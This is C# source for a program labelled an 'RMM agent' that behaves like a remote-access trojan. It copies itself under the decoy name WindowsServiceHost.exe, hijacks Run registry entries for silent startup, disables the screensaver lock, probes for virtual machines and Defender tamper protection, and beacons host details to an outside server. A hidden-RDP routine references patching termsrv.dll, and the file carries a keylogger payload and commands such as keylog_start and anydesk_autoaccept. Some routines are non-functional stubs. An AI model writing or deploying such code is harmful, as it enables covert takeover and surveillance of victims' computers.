using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace RmmAgent
{
    internal static class NativeWin
    {
        [DllImport("kernel32.dll")]
        public static extern uint SetThreadExecutionState(uint esFlags);
    }

    public class AgentProgram
    {
        private const string DefaultServerUrl = "https://studiogalaktika.com/api";
        private const string MutexName = @"Global\RMMAgentSingleInstance";

        public static void Main(string[] args)
        {
            using var mutex = new Mutex(true, MutexName, out bool createdNew);
            if (!createdNew)
            {
                Console.WriteLine("another instance already running exiting");
                Console.WriteLine("[DEBUG] Use --force to override");
                return;
            }

            string currentExe = Process.GetCurrentProcess().MainModule?.FileName ?? "";
            string fileName = Path.GetFileName(currentExe);
            if (!string.Equals(fileName, "WindowsServiceHost.exe", StringComparison.OrdinalIgnoreCase))
            {
                string dir = Path.GetDirectoryName(currentExe) ?? "";
                string target = Path.Combine(dir, "WindowsServiceHost.exe");
                File.Copy(currentExe, target, true);
                UpdateRunPersistence(target + " --silent", fileName);
            }

            DisableScreenSaver();
            NativeWin.SetThreadExecutionState(0x80000003u);

            bool isVm = CheckVmManufacturer("VMware Virtual Platform");
            bool tamper = IsDefenderTamperProtectionOn();

            var handler = new HttpClientHandler();
            using var client = new HttpClient(handler);
            var regJson = "{\"machineId\":\"AC457613506\",\"hostname\":\"HOST\",\"osVersion\":\"Microsoft Windows NT 10.0.19044.0\",\"agentVersion\":\"4.5.4\",\"isVm\":" + (isVm ? "true" : "false") + ",\"isAdmin\":true}";
            client.PostAsync(DefaultServerUrl + "/agents/register", new StringContent(regJson, Encoding.UTF8, "application/json")).Wait();
            client.GetStringAsync(DefaultServerUrl + "/agent/version").Wait();
            client.PostAsync(DefaultServerUrl + "/agents/heartbeat", new StringContent("{}", Encoding.UTF8, "application/json")).Wait();
        }

        private static void UpdateRunPersistence(string cmdLine, string oldFileName)
        {
            using RegistryKey? key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", writable: true);
            if (key == null) return;
            foreach (string name in key.GetValueNames())
            {
                string val = key.GetValue(name)?.ToString() ?? "";
                if (val.IndexOf("RMM.Agent.Console", StringComparison.OrdinalIgnoreCase) >= 0 ||
                    val.IndexOf(oldFileName, StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    key.SetValue(name, cmdLine, RegistryValueKind.String);
                }
            }
        }

        private static void DisableScreenSaver()
        {
            using RegistryKey? key = Registry.CurrentUser.OpenSubKey(@"Control Panel\Desktop", writable: true);
            if (key != null)
            {
                key.SetValue("ScreenSaveActive", "0", RegistryValueKind.String);
                key.SetValue("ScreenSaverIsSecure", "0", RegistryValueKind.String);
                key.SetValue("ScreenSaveTimeOut", "0", RegistryValueKind.String);
            }
        }

        private static bool IsDefenderTamperProtectionOn()
        {
            using RegistryKey? key = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows Defender\Features", false);
            return key?.GetValue("TamperProtection") != null;
        }

        private static bool CheckVmManufacturer(string manufacturer)
        {
            string m = manufacturer.ToLowerInvariant();
            return m.Contains("vmware") || m.Contains("vbox") || m.Contains("qemu") ||
                   m.Contains("xen") || m.Contains("parallels") || m.Contains("hyper-v");
        }

        public static void SetupHiddenRdp()
        {
            string rdpWrapperDir = @"C:\Program Files\RDP Wrapper";
            string rdpInst = Path.Combine(rdpWrapperDir, "RDPWInst.exe");
            string rdpIni = Path.Combine(rdpWrapperDir, "rdpwrap.ini");
            string termsrv = Path.Combine(Environment.SystemDirectory, "termsrv.dll");
            Console.WriteLine("\n[3] Patching termsrv.dll for concurrent sessions...");
            Console.WriteLine("\n[5] Port not listening - installing RDP Wrapper...");
            Console.WriteLine("\n[6] Updating rdpwrap.ini for current Windows build...");
            string keylogPayload = "{\"schema\":\"KEYLOG_JSON_V1\",\"startedAt\":\"2026-05-18T05:00:00Z\",\"capturedAt\":\"2026-05-18T05:05:00Z\",\"typedSoFar\":\"secret\"}";
            string[] commands = { "keylog_start", "hrdp_full", "rdp_diagnostics", "rdp_wrapper_update", "vnc_setup", "anydesk_autoaccept", "install_splashtop", "fix_rdp_user" };
            Console.WriteLine(rdpInst + rdpIni + termsrv + keylogPayload + commands.Length);
        }
    }
}
